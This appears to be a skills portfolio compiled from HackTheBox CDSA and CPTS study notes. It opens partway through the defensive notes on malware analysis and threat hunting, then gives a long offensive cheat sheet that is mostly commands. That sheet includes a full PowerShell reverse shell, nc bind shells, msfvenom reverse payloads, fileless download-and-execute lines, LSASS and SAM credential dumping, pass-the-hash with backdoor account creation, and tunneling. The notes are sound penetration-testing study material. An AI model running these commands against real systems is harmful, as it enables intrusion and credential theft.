monodis --output=code /path/to/dotnet_malware.exe
```

**Windows (PowerShell):**

```powershell
Get-FileHash -Algorithm MD5 C:\Samples\malware.exe
Get-FileHash -Algorithm SHA256 C:\Samples\malware.exe
strings C:\Samples\malware.exe
floss C:\Samples\malware.exe
upx -d -o unpacked.exe C:\Samples\packed\credential_stealer.exe
```

---

### Dynamic Malware Analysis

**Tools and workflow:**

- **Process Monitor (ProcMon)** — Monitor file system, registry, and process activity in real time
- **Noriben** — Python wrapper for ProcMon; applies malware-specific filters and generates readable reports:
    
    ```cmd
    python .\Noriben.py
    ```
    
- **Regshot** — Before/after registry snapshots
- **Wireshark / FakeNet-NG / INetSim** — Network traffic capture and simulation

---

### Disk Forensics — Autopsy

Capabilities used with Autopsy:

- **File Structure Insight** — Navigate disk image directories
- **Web Artifacts Analysis** — Browser cache, history, cookies
- **Keyword Search** — Full-disk keyword hunting (e.g. `powershell.exe`)
- **Deleted File Recovery** — Carved files from unallocated space
- **Attached Devices** — USB device history
- **Timeline Analysis** — Event correlation across the file system
- **Email Carving** — Internal threat investigation

---

## 7. Malware Analysis

### Code Analysis & Reverse Engineering (IDA Pro)

Key capabilities demonstrated:

- Import a PE binary and navigate between **Graph View** (control flow) and **Text View** (assembly + addresses)
- Identify and rename unknown functions (`sub_XXXXXX` → meaningful names)
- Trace **Windows API calls** by cross-referencing the Import Address Table (`.idata` section)
- Decode arguments passed to WinAPI functions via register inspection (`rcx`, `rdx`, `r8d`, `r9d`)
- Identify sandbox detection routines (VMware Tools registry checks via `RegOpenKeyExA`)
- Identify network functions (`WSAStartup`, `getaddrinfo`, `connect`) and extract hardcoded C2 IOCs

**Key WinAPI functions analysed:**

- `RegOpenKeyExA` / `RegQueryValueExA` — Registry-based sandbox detection
- `ShellExecuteA` — Ping-based sleep delay mechanism
- `WSAStartup` / `getaddrinfo` / `connect` — Network C2 initialisation
- `CreateRemoteThread` — Process injection
- `SeDebugPrivilege` — Credential dumping pre-condition

---

### PE File Analysis Techniques

|Technique|Tool|Purpose|
|---|---|---|
|Magic byte identification|`file`, `hexdump`, HxD|Confirm PE (MZ header: `4D 5A`)|
|MD5 / SHA256|`md5sum`, `sha256sum`, `Get-FileHash`|Fingerprinting and IoC sharing|
|IMPHASH|`pefile` Python module|Group malware by identical import order|
|SSDEEP|`ssdeep`|Find near-duplicate variants|
|Section entropy|Custom Python + `pefile`|Detect packed/encrypted payloads (entropy > 7.8)|
|String extraction|`strings`, `floss`|Uncover embedded paths, IPs, C2 domains|
|UPX unpacking|`upx -d`|Restore packed binary for analysis|
|.NET decompilation|`monodis`, `dnSpy`|Recover class/method names for YARA/Sigma|

---

## 8. Threat Hunting

### Methodology

**Structured process applied across all hunts:**

1. **Stage Setting** — Verify tooling (EDR, SIEM, IDS), subscribe to threat intel feeds
2. **Hypothesis Formulation** — Based on threat reports, OSINT, professional intuition
3. **Hunt Design** — Identify data sources, define IOCs, plan queries
4. **Data Gathering** — Execute SPL/KQL queries, ETW collection, PCAP analysis
5. **Result Evaluation** — Confirm or refute hypothesis
6. **Threat Mitigation** — Isolation, eradication, validation
7. **Documentation & Sharing** — Lessons learned, rule creation, threat intel output

### Frameworks Applied

- **MITRE ATT&CK** — TTP mapping for all detections
- **Cyber Kill Chain** — Contextualising attack phases
- **Diamond Model** — Adversary ↔ Capability ↔ Infrastructure ↔ Victim analysis
- **Pyramid of Pain** — Prioritising IOC types (Hash → IP → Domain → Tools → TTPs)

### Parent-Child Process Hunting

Abnormal relationships investigated and detected:

- `notepad.exe` → `cmd.exe` / `powershell.exe`
- `spoolsv.exe` → `whoami.exe`
- `svchost.exe` → `mshta.exe`
- `winword.exe` → `powershell.exe`

**ETW-based detection (bypasses Sysmon Event ID 1 parent PID spoofing):**

```cmd
SilkETW.exe -t user -pn Microsoft-Windows-Kernel-Process -ot file -p C:\windows\temp\etw.json
```

**Parent PID Spoofing Demo:**

```powershell
powershell -ep bypass
Import-Module .\psgetsys.ps1
[MyProcess]::CreateProcessFromParent([PID of spoolsv.exe], "C:\Windows\System32\cmd.exe", "")
```

### Threat Hunting Data Sources Reference

|Source|Use Case|
|---|---|
|`WinEventLog:Sysmon`|Process, network, file, registry activity|
|`WinEventLog:Security`|Auth events, privilege assignment, object access|
|`WinEventLog:SilkService-Log`|ETW-sourced LDAP, PowerShell, process events|
|`linux:syslog`|Linux host corroboration|
|`conn.log` (Zeek)|Beaconing, exfiltration volume analysis|
|`dns.log` (Zeek)|DNS tunnelling, C2 domain resolution|
|`dce_rpc.log` (Zeek)|PsExec, PrintNightmare spooler functions|
|EVE JSON (Suricata)|Alert, HTTP, DNS, TLS, flow metadata|

---

_All skills above were validated through hands-on labs in the HTB Academy CDSA learning path. Commands, queries, and rules are drawn directly from my personal study notes._


---

# ⚔️ Technical Skills — HTB Certified Penetration Testing Specialist (CPTS)

> The following technical skills were developed and documented during preparation for the **HTB CPTS** certification. Each section reflects hands-on, lab-validated knowledge extracted from my personal study notes. Skills are organised by attack phase and backed by specific tool syntaxes, commands, and techniques I know how to use.

---

## Table of Contents

1. [Network Enumeration (Nmap)](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#1-network-enumeration-nmap)
2. [Service Footprinting](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#2-service-footprinting)
3. [File Transfers](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#3-file-transfers)
4. [Shells & Payloads](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#4-shells--payloads)
5. [Metasploit Framework](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#5-metasploit-framework)
6. [Password Attacks](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#6-password-attacks)
7. [Pivoting, Tunneling & Port Forwarding](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#7-pivoting-tunneling--port-forwarding)
8. [Active Directory Enumeration & Attacks](https://claude.ai/chat/df9bc183-2731-42cf-9c66-d87b4044c92a#8-active-directory-enumeration--attacks)

---

## 1. Network Enumeration (Nmap)

### Host Discovery

Able to identify live hosts using multiple discovery techniques, understanding when to use each based on network position (local vs. routed).

**Scan a network range (ICMP ping sweep):**

```bash
sudo nmap 10.129.2.0/24 -sn -oA tnet | grep for | cut -d" " -f5
```

**Scan from a pre-built host list:**

```bash
sudo nmap -sn -oA tnet -iL hosts.lst | grep for | cut -d" " -f5
```

**Force ICMP echo only (disable ARP, useful for remote/routed targets):**

```bash
sudo nmap 10.0.0.18 -sn --disable-arp-ping -PE --packet-trace
```

**Determine OS from TTL value:**

|Operating System|Default TTL|
|---|---|
|Linux / macOS|64|
|Windows|128|
|Cisco / Network Gear|255|

---

### Port & Service Scanning

**6 possible port states:** `open`, `closed`, `filtered`, `unfiltered`, `open|filtered`, `closed|filtered`

**SYN scan (stealth, requires root — default as root):**

```bash
sudo nmap 10.129.2.18 -sS -p 80,443,3389
```

**Full TCP connect scan (no root required):**

```bash
nmap 10.129.2.18 -sT -p-
```

**UDP scan:**

```bash
sudo nmap 10.129.2.18 -sU --top-ports=20
```

**Port selection options:**

- `-p 80` — single port
- `-p 80,443` — multiple ports
- `-p 1-100` — range
- `-p-` — all 65535 ports
- `-F` — top 100 ports (fast)
- `--top-ports=10` — top N ports by frequency

**Service version detection:**

```bash
sudo nmap 10.129.2.28 -p- -sV --stats-every=5s -v
```

---

### Nmap Scripting Engine (NSE)

**NSE Script Categories:**

|Category|Purpose|
|---|---|
|`auth`|Credential determination|
|`brute`|Brute-force login attempts|
|`default`|Standard scripts run with `-sC`|
|`discovery`|Service evaluation|
|`exploit`|Known vulnerability exploitation|
|`vuln`|Vulnerability identification|
|`safe`|Non-intrusive scripts|
|`version`|Service version extension|

**Run default scripts:**

```bash
sudo nmap 10.129.2.28 -sC -sV -p 25
```

**Run specific scripts:**

```bash
sudo nmap 10.129.2.28 -p 25 --script banner,smtp-commands
```

**Aggressive scan (OS detection + version + scripts + traceroute):**

```bash
sudo nmap 10.129.2.28 -A
```

**Vulnerability scan against a port:**

```bash
sudo nmap 10.129.2.28 -p 80 -sV --script vuln
```

---

### Scan Performance & Timing

**Timing templates:**

- `-T 0` / `paranoid` — maximum stealth
- `-T 1` / `sneaky` — slow, IDS evasion
- `-T 2` / `polite` — reduced bandwidth
- `-T 3` / `normal` — default
- `-T 4` / `aggressive` — faster (recommended for CTFs/labs)
- `-T 5` / `insane` — fastest, risk of missed results

**Max retries (reduce for speed):**

```bash
sudo nmap 10.129.2.28 -p- --max-retries 0 -T 4
```

---

## 2. Service Footprinting

### Infrastructure Enumeration (Passive)

**Subdomain discovery via Certificate Transparency (crt.sh):**

```bash
curl -s "https://crt.sh/?q=<domain>&output=json" | jq . | grep name | cut -d":" -f2 | grep -v "CN=" | cut -d'"' -f2 | sort -u
```

**DNS records enumeration:**

```bash
dig any <domain>
dig ns <domain>
dig axfr <domain> @<nameserver-ip>   # Zone transfer attempt
```

**Subdomain brute-force with DNSenum:**

```bash
dnsenum --dnsserver <IP> --enum -p 0 -s 0 -f /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt <domain>
```

**Correlate discovered IPs with Shodan:**

```bash
for i in $(cat ip-addresses.txt); do shodan host $i; done
```

**Cloud storage discovery:**

- Google Dorks: `inurl:<company> site:s3.amazonaws.com`, `intext:<company> site:blob.core.windows.net`
- [GrayHatWarfare](https://buckets.grayhatwarfare.com/) for misconfigured S3/Azure/GCP buckets

---

### FTP (Port 21)

**Enumerate with Nmap scripts:**

```bash
sudo nmap -sV -p21 -sC -A <IP>
```

**Connect and interact:**

```bash
ftp <IP>            # interactive client
```

**Download all files recursively (anonymous):**

```bash
wget -m --no-passive ftp://anonymous:anonymous@<IP>
```

**Key config risks:** `anonymous_enable=YES`, `ls_recurse_enable=YES`, `hide_ids=YES`

---

### SMB (Ports 139/445)

**List shares (null session):**

```bash
smbclient -N -L //<IP>
```

**Connect to a specific share:**

```bash
smbclient //<IP>/<share>
```

**Full SMB enumeration with rpcclient:**

```bash
rpcclient -U "" <IP>
```

|rpcclient Command|Description|
|---|---|
|`srvinfo`|Server information|
|`enumdomains`|List all domains|
|`netshareenumall`|List all shares|
|`enumdomusers`|List domain users|
|`queryuser <RID>`|User details|
|`querygroup <RID>`|Group details|

**Brute-force RIDs to enumerate users:**

```bash
for i in $(seq 500 1100); do rpcclient -N -U "" <IP> -c "queryuser 0x$(printf '%x\n' $i)" | grep "User Name\|user_rid\|group_rid" && echo ""; done
```

**One-stop enumeration with Enum4Linux-ng:**

```bash
./enum4linux-ng.py <IP> -A
```

**Map shares and permissions:**

```bash
smbmap -H <IP>
netexec smb <IP> -u '' -p '' --shares
```

---

### NFS (Port 2049)

**Enumerate NFS shares:**

```bash
sudo nmap -p111,2049 -sV -sC <IP>
showmount -e <IP>
```

**Mount a share:**

```bash
sudo mount -t nfs <IP>:/ ./mnt/ -o nolock
```

**List with UIDs/GIDs (useful for privilege matching):**

```bash
ls -n ./mnt/
```

**Unmount:**

```bash
sudo umount ./mnt
```

---

### DNS (Port 53)

|Query Type|Command|Purpose|
|---|---|---|
|NS query|`dig ns <domain>`|Find name servers|
|ANY query|`dig any <domain>`|All available records|
|Zone transfer|`dig axfr <domain> @<ns-ip>`|Full zone dump|
|Version|`dig chaos txt version.bind @<IP>`|DNS server version|

**DNS record types:**

|Record|Description|
|---|---|
|`A`|IPv4 address|
|`AAAA`|IPv6 address|
|`MX`|Mail servers|
|`NS`|Name servers|
|`TXT`|SPF, DMARC, verification records|
|`CNAME`|Alias to another name|
|`PTR`|Reverse lookup|
|`SOA`|Zone authority information|

---

### SMTP (Port 25/465/587)

**Connect and enumerate via Telnet:**

```bash
telnet <IP> 25
```

**VRFY to confirm users (252 = exists, 550 = not found):**

```bash
VRFY <username>
```

**Nmap enumeration:**

```bash
sudo nmap -sC -sV -p25 <IP>
sudo nmap <IP> -p25 --script smtp-open-relay -v
```

---

### SNMP (UDP 161/162)

**Walk all OIDs with community string:**

```bash
snmpwalk -v2c -c public <IP>
```

**Brute-force community strings:**

```bash
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt <IP>
```

**Brute-force OIDs once community string is known:**

```bash
braa public@<IP>:.1.3.6.*
```

**Key OIDs:**

|OID|Information|
|---|---|
|`.1.3.6.1.2.1.1.1.0`|System description / OS version|
|`.1.3.6.1.2.1.1.4.0`|Admin contact (often reveals usernames)|
|`.1.3.6.1.2.1.1.5.0`|Hostname|
|`.1.3.6.1.2.1.1.6.0`|Location|

---

### MySQL (Port 3306) / MSSQL (Port 1433)

**MySQL connection:**

```bash
mysql -u <user> -p<password> -h <IP>
```

**Useful MySQL commands:**

```sql
show databases;
use <database>;
show tables;
select * from <table> where <column> = "<value>";
```

**MSSQL enumeration with Nmap:**

```bash
sudo nmap --script ms-sql-info,ms-sql-empty-password,ms-sql-xp-cmdshell,ms-sql-config,ms-sql-ntlm-info --script-args mssql.instance-port=1433 -sV -p 1433 <IP>
```

**MSSQL connection (Impacket):**

```bash
python3 mssqlclient.py Administrator@<IP> -windows-auth
```

---

### Remote Management Protocols

**SSH audit:**

```bash
./ssh-audit.py <IP>
ssh -v <user>@<IP> -o PreferredAuthentications=password
```

**Rsync enumeration:**

```bash
nc -nv <IP> 873
rsync -av --list-only rsync://<IP>/dev
```

**RDP enumeration:**

```bash
nmap -sV -sC <IP> -p3389 --script rdp*
xfreerdp /u:<user> /p:'<pass>' /v:<IP> /f
```

**WinRM:**

```bash
nmap -sV -sC <IP> -p5985,5986 --disable-arp-ping -n
evil-winrm -i <IP> -u <user> -p <pass>
```

**WMI (Impacket):**

```bash
wmiexec.py <user>:'<pass>'@<IP> "hostname"
```

---

## 3. File Transfers

### Windows — Download Methods

**PowerShell Base64 (for small files):**

```powershell
# On Linux — encode:
cat id_rsa | base64 -w 0; echo

# On Windows — decode:
[IO.File]::WriteAllBytes("C:\file", [Convert]::FromBase64String("<base64>"))
Get-FileHash C:\file -Algorithm md5   # verify
```

**PowerShell WebClient downloads:**

```powershell
(New-Object Net.WebClient).DownloadFile('<URL>', '<outfile>')
(New-Object Net.WebClient).DownloadFileAsync('<URL>', '<outfile>')

# Fileless — execute in memory:
IEX (New-Object Net.WebClient).DownloadString('<URL>')
(New-Object Net.WebClient).DownloadString('<URL>') | IEX
```

**Invoke-WebRequest (PowerShell 3.0+):**

```powershell
Invoke-WebRequest <URL> -OutFile output.ps1
# Bypass IE first-launch error:
Invoke-WebRequest <URL> -UseBasicParsing | IEX
# Bypass SSL/TLS:
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
```

**SMB download (Impacket server):**

```bash
# Kali — start SMB server with auth:
sudo impacket-smbserver share -smb2support /tmp/share -user test -password test

# Windows — mount and copy:
net use n: \\<kali-ip>\share /user:test test
copy \\<kali-ip>\share\nc.exe
```

**FTP download (pyftpdlib):**

```bash
# Kali — start FTP server:
sudo python3 -m pyftpdlib --port 21

# Windows — PowerShell download:
(New-Object Net.WebClient).DownloadFile('ftp://<IP>/file.txt', 'C:\output.txt')
```

---

### Windows — Upload Methods

**PowerShell Base64 upload:**

```powershell
[Convert]::ToBase64String((Get-Content -path "C:\file" -Encoding byte))
```

**Python uploadserver:**

```bash
# Kali:
pip3 install uploadserver
python3 -m uploadserver 9000

# Windows — upload with PSUpload.ps1:
IEX(New-Object Net.WebClient).DownloadString('https://.../PSUpload.ps1')
Invoke-FileUpload -Uri http://<kali>:9000/upload -File C:\Windows\System32\drivers\etc\hosts
```

**WebDAV upload (SMB over HTTP):**

```bash
# Kali — start WebDAV server:
sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp --auth=anonymous

# Windows — connect and upload:
dir \\<kali-ip>\DavWWWRoot
copy "C:\file.txt" \\<kali-ip>\DavWWWRoot\
```

---

### Linux — Download Methods

**Wget / cURL:**

```bash
wget <URL> -O /tmp/file.sh
curl -o /tmp/file.sh <URL>
```

**Fileless execution:**

```bash
curl <URL> | bash
wget -qO- <URL> | python3
```

**Bash /dev/tcp (no tools available):**

```bash
exec 3<>/dev/tcp/<attacker-ip>/4444
cat <&3 > received_file
exec 3<&-; exec 3>&-
```

**Python/PHP/Ruby/Perl one-liners:**

```bash
# Python3:
python3 -c 'import urllib.request;urllib.request.urlretrieve("<URL>", "out.sh")'

# PHP:
php -r '$file = file_get_contents("<URL>"); file_put_contents("out.sh",$file);'

# Ruby:
ruby -e 'require "net/http"; File.write("out.sh", Net::HTTP.get(URI.parse("<URL>")))'
```

**Serve files from target to attacker (host a webserver):**

```bash
python3 -m http.server 8080
php -S 0.0.0.0:8000
ruby -run -ehttpd . -p8000
```

---

### Living Off the Land (LotL)

- **Windows:** [LOLBAS Project](https://lolbas-project.github.io/) — search `/download` or `/upload`
- **Linux:** [GTFOBins](https://gtfobins.github.io/) — search `+file download` or `+file upload`

**Bitsadmin (Windows download):**

```cmd
bitsadmin /transfer wcb /priority foreground http://<IP>:8000/nc.exe C:\nc.exe
```

**Certutil (Windows download — flagged by AV):**

```cmd
certutil.exe -verifyctl -split -f http://<IP>:8000/nc.exe
```

**OpenSSL (Linux file transfer):**

```bash
# Attacker — serve:
openssl req -newkey rsa:2048 -nodes -keyout key.pem -x509 -days 365 -out cert.pem
openssl s_server -quiet -accept 80 -cert cert.pem -key key.pem < /tmp/file.sh

# Victim — receive:
openssl s_client -connect <attacker-ip>:80 -quiet > file.sh
```

**CertReq.exe upload (Windows):**

```bash
# Kali — listen:
sudo nc -lvnp 8000
# Windows — upload:
certreq.exe -Post -config http://<kali-ip>:8000/ c:\windows\win.ini
```

---

## 4. Shells & Payloads

### Bind vs. Reverse Shells

**Bind shell (listener on target):**

```bash
# Target:
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -l <IP> 7777 > /tmp/f

# Attacker:
nc -nv <target-ip> 7777
```

**Reverse shell (target connects back):**

```bash
# Attacker — listen:
sudo nc -lvnp 443

# Target (Windows PowerShell):
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('<attacker-ip>',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

> Reference: [PayloadsAllTheThings Reverse Shell Cheatsheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)

---

### MSFvenom Payloads

**Staged vs. Stageless:**

- Staged (`windows/meterpreter/reverse_tcp`) — small loader, downloads the rest; `/` separator in name
- Stageless (`windows/meterpreter_reverse_tcp`) — self-contained; `_` separator in name

**Build a stageless ELF payload (Linux):**

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<ip> LPORT=443 -f elf > payload.elf
```

**Build a stageless Windows EXE:**

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<ip> LPORT=443 -f exe > payload.exe
```

**Windows Meterpreter staged:**

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f exe > meter.exe
```

---

### Spawning Interactive Shells

When landing in a limited shell, upgrade to a full TTY:

```bash
/bin/sh -i
python3 -c 'import pty;pty.spawn("/bin/bash")'
perl -e 'exec "/bin/sh";'
ruby -e 'exec "/bin/sh"'
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
vim -c ':!/bin/sh'
```

---

### Web Shells

**PHP web shell upload bypass (Burp Suite):**

- Upload `.php` file disguised as an image
- Change `Content-Type` header from `application/php` → `image/gif`
- Access shell at: `https://<target>/images/vendor/shell.php`

**Laudanum web shells** (pre-built ASP, ASPX, PHP, JSP — located in `/usr/share/laudanum/`)

**Antak ASPX webshell** — provides a PowerShell interface through the browser

---

## 5. Metasploit Framework

### Core Workflow

```bash
msfconsole -q           # quiet start
search <term>           # find modules
use <module>
info                    # show module details
show options            # show required params
set RHOSTS <ip>
set LHOST <ip>
run / exploit
```

**Search shortcuts:**

```bash
grep meterpreter show payloads
grep meterpreter grep reverse_tcp show payloads
```

**Database integration:**

```bash
db_nmap -sV -p- -T5 -A <IP>   # scan and save results to DB
hosts                           # view discovered hosts
services                        # view discovered services
```

---

### Key Module Types

|Type|Path Pattern|Purpose|
|---|---|---|
|Auxiliary|`auxiliary/scanner/...`|Scanning, enumeration|
|Exploit|`exploit/windows/...`|Exploitation modules|
|Payload|`payload/windows/...`|Code to run post-exploit|
|Post|`post/multi/...`|Post-exploitation|

---

### Meterpreter

Runs entirely in memory via DLL injection — stealthy, no files written to disk.

**Essential Meterpreter commands:**

```
sysinfo              # OS and architecture
getuid               # current user context
hashdump             # dump SAM hashes
lsa_dump_sam         # SAM via Kiwi
lsa_dump_secrets     # LSA secrets
ps                   # list processes
migrate <PID>        # migrate to another process
shell                # drop to cmd.exe
upload / download    # file transfers
```

**Local exploit suggester (privilege escalation):**

```bash
use post/multi/recon/local_exploit_suggester
set SESSION <id>
run
```

---

### Sessions & Jobs

```bash
sessions -l          # list active sessions
sessions -i <id>     # interact with session
background           # background current session
jobs                 # list background jobs
```

---

### Firewall / IDS Evasion with MSFvenom

**Encoding a payload:**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<ip> LPORT=443 -e x86/shikata_ga_nai -i 5 -f exe > encoded.exe
```

**Listing available encoders:**

```bash
show encoders
```

---

## 6. Password Attacks

### Hash Cracking

**Identify hash type:**

```bash
hashid -m '<hash>'
```

**Hashcat attack modes:**

|Mode|Flag|Description|
|---|---|---|
|Dictionary|`-a 0`|Wordlist attack|
|Combinator|`-a 1`|Two wordlists combined|
|Mask|`-a 3`|Pattern-based brute force|
|Rule-based|`-a 0 -r <rules>`|Dictionary + mutations|

**Common Hashcat hash types:**

|Hash|`-m` value|
|---|---|
|MD5|`0`|
|NTLM|`1000`|
|NTLMv2|`5600`|
|Kerberos TGS (Kerberoast)|`13100`|
|DCC2 (cached domain)|`2100`|

**Dictionary attack:**

```bash
hashcat -a 0 -m 0 <hash> /usr/share/wordlists/rockyou.txt
```

**Dictionary + rules (best64):**

```bash
hashcat -a 0 -m 0 <hash> /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

**Mask attack (e.g., `Admin123!` pattern):**

```bash
hashcat -a 3 -m 0 <hash> '?u?l?l?l?l?d?d?s'
```

|Mask Symbol|Character Set|
|---|---|
|`?l`|a-z lowercase|
|`?u`|A-Z uppercase|
|`?d`|0-9 digits|
|`?s`|Special characters|
|`?a`|All of the above|

---

### Remote Password Attacks

**Multi-protocol brute forcing with NetExec:**

```bash
netexec smb <IP> -u user.list -p password.list
netexec winrm <IP> -u user.list -p password.list
netexec smb <IP> -u Administrator -d . -H <NTLM-hash>   # Pass-the-Hash
```

**Hydra:**

```bash
hydra -L user.list -P password.list ssh://<IP>
hydra -L user.list -P password.list rdp://<IP>
hydra -L user.list -P password.list smb://<IP>
```

**Connect after credential discovery:**

```bash
evil-winrm -i <IP> -u <user> -p <pass>
xfreerdp /v:<IP> /u:<user> /p:'<pass>'
```

---

### Windows Credential Extraction

**Dump SAM/SYSTEM/SECURITY hives (requires local admin):**

```cmd
reg.exe save hklm\sam C:\sam.save
reg.exe save hklm\system C:\system.save
reg.exe save hklm\security C:\security.save
```

**Extract hashes offline with secretsdump:**

```bash
secretsdump.py -sam sam.save -security security.save -system system.save LOCAL
```

**Crack NT hashes:**

```bash
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt
```

**Remote SAM/LSA dump via NetExec:**

```bash
netexec smb <IP> --local-auth -u <user> -p <pass> --sam
netexec smb <IP> --local-auth -u <user> -p <pass> --lsa
```

**LSASS memory dump (Task Manager or PowerShell):**

```powershell
Get-Process lsass
rundll32 C:\windows\system32\comsvcs.dll, MiniDump <PID> C:\lsass.dmp full
```

**Parse LSASS dump on Linux:**

```bash
pypykatz lsa minidump lsass.dmp
```

**DPAPI credential decryption (Chrome, Outlook, RDP):**

```
mimikatz: dpapi::chrome /in:"...\Login Data" /unprotect
```

---

### Lateral Movement — Pass-the-Hash (PtH)

PtH authenticates using an NTLM hash instead of a plaintext password.

**Mimikatz PtH (opens new cmd as target user):**

```cmd
mimikatz.exe privilege::debug "sekurlsa::pth /user:<user> /rc4:<hash> /domain:<domain> /run:cmd.exe" exit
```

**Impacket psexec:**

```bash
impacket-psexec <user>@<IP> -hashes :<NTLM-hash>
```

**Evil-WinRM:**

```bash
evil-winrm -i <IP> -u <user> -H <NTLM-hash>
```

**RDP PtH (requires DisableRestrictedAdmin = 0):**

```bash
xfreerdp /v:<IP> /u:<user> /pth:<NTLM-hash>
# Enable on target:
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f
```

**PowerShell Invoke-TheHash (no local admin required on attacker):**

```powershell
Import-Module .\Invoke-TheHash.psd1
Invoke-SMBExec -Target <IP> -Domain <domain> -Username <user> -Hash <NTLM> -Command "net user backdoor P@ss /add && net localgroup administrators backdoor /add"
Invoke-WMIExec -Target <IP> -Domain <domain> -Username <user> -Hash <NTLM> -Command "<base64-powershell-revshell>"
```

---

### Lateral Movement — Pass-the-Ticket (PtT)

Uses stolen Kerberos tickets for authentication instead of hashes.

**Dump tickets with Mimikatz:**

```cmd
privilege::debug
sekurlsa::tickets /export         # saves .kirbi files
sekurlsa::ekeys                   # extract AES keys for OverPass-the-Hash
```

**Dump tickets with Rubeus:**

```cmd
Rubeus.exe dump /nowrap
```

**OverPass-the-Hash (hash → TGT):**

```cmd
# Mimikatz:
sekurlsa::pth /domain:<domain> /user:<user> /ntlm:<hash>

# Rubeus (AES256 — less detectable):
Rubeus.exe asktgt /domain:<domain> /user:<user> /aes256:<key> /nowrap
```

**Pass the Ticket (inject ticket into session):**

```cmd
# Rubeus — request and inject in one step:
Rubeus.exe asktgt /domain:<domain> /user:<user> /rc4:<hash> /ptt

# Mimikatz — inject .kirbi file:
kerberos::ptt "C:\path\ticket.kirbi"
```

**PowerShell Remoting with PtT:**

```powershell
Enter-PSSession -ComputerName DC01
```

---

## 7. Pivoting, Tunneling & Port Forwarding

### SSH Tunneling

**Local port forwarding (forward a specific remote service to local):**

```bash
ssh -L <local-port>:localhost:<remote-port> <user>@<pivot-ip>
# Example — access MySQL on pivot via local port 1234:
ssh -L 1234:localhost:3306 ubuntu@<pivot-ip>
```

**Dynamic port forwarding (SOCKS proxy — full network access via proxychains):**

```bash
ssh -D 9050 ubuntu@<pivot-ip>

# Configure proxychains:
echo "socks4 127.0.0.1 9050" >> /etc/proxychains.conf

# Use any tool through the pivot:
proxychains nmap -v -Pn -sT 172.16.5.19
proxychains xfreerdp /v:172.16.5.19 /u:victor /p:pass@123
proxychains msfconsole
```

**Remote / Reverse port forwarding (pivot connects back to attacker):**

```bash
ssh -R <attacker-port>:<target-ip>:<target-port> <user>@<attacker-ip>
```

---

### Chisel (TCP/UDP Tunneling over HTTP)

**Download and build:**

```bash
git clone https://github.com/jpillora/chisel.git
# Or use a pre-built release:
wget https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64.gz
```

**Standard pivot (pivot = server, attacker = client):**

```bash
# On pivot host:
./chisel server -v -p 1234 --socks5

# On attack host:
./chisel client -v <pivot-ip>:1234 socks
# Configure proxychains to use 127.0.0.1:1080
```

**Reverse pivot (useful when inbound connections to pivot are blocked):**

```bash
# On attack host:
sudo ./chisel server --reverse -v -p 1234 --socks5

# On pivot host (connects outbound to attacker):
./chisel client -v <attacker-ip>:1234 R:socks
```

---

### Ligolo-ng (Transparent Tunneling)

Ligolo-ng creates a virtual network interface, making the internal network directly routable from the attack host — no proxychains needed.

**Setup:**

```bash
# Attack host — run the proxy:
sudo ./proxy -selfcert

# Pivot host — connect the agent:
./agent -connect <attacker-ip>:11601 --ignore-cert
```

**In Ligolo-ng console:**

```
session          # select the active session
autoroute        # select the internal subnet (e.g., 172.16.5.0/24)
# Create new interface → start tunnel
```

After tunnel is started, the internal subnet is reachable directly:

```bash
nmap -sV 172.16.5.19     # no proxychains needed
xfreerdp /v:172.16.5.19 /u:victor /p:pass@123
```

---

### Socat (Relay / Redirection)

**Reverse shell relay (redirect incoming connections to another host):**

```bash
socat TCP-LISTEN:<port>,fork TCP:<target-ip>:<port>
```

**Bind shell relay:**

```bash
socat TCP-LISTEN:<port>,fork TCP:<target-ip>:<port>
```

---

### Other Pivoting Tools

**sshuttle (transparent SSH-based VPN):**

```bash
sshuttle -r ubuntu@<pivot-ip> 172.16.5.0/23 --ssh-cmd "ssh -i priv-key"
```

**Plink.exe (SSH from Windows):**

```cmd
plink.exe -D 9050 ubuntu@<pivot-ip>
```

**Windows Netsh (local port forwarding — no additional tools):**

```cmd
netsh interface portproxy add v4tov4 listenport=<port> listenaddress=0.0.0.0 connectport=<port> connectaddress=<internal-ip>
```

**DNS tunneling with dnscat2:**

```bash
# Server (attacker):
ruby dnscat2.rb --dns "domain=<domain>,host=<attacker-ip>"

# Client (pivot):
./dnscat2 --secret=<secret> <domain>
```

**ICMP tunneling with ptunnel-ng:**

```bash
# Server: ptunnel-ng
# Client: ptunnel-ng -p <server-ip> -lp <local-port> -da <dest-ip> -dp <dest-port>
```

**SocksOverRDP (RDP as pivot):**

```
SocksOverRDP-Plugin.dll + SocksOverRDP-Server.exe → route traffic through RDP session
```

---

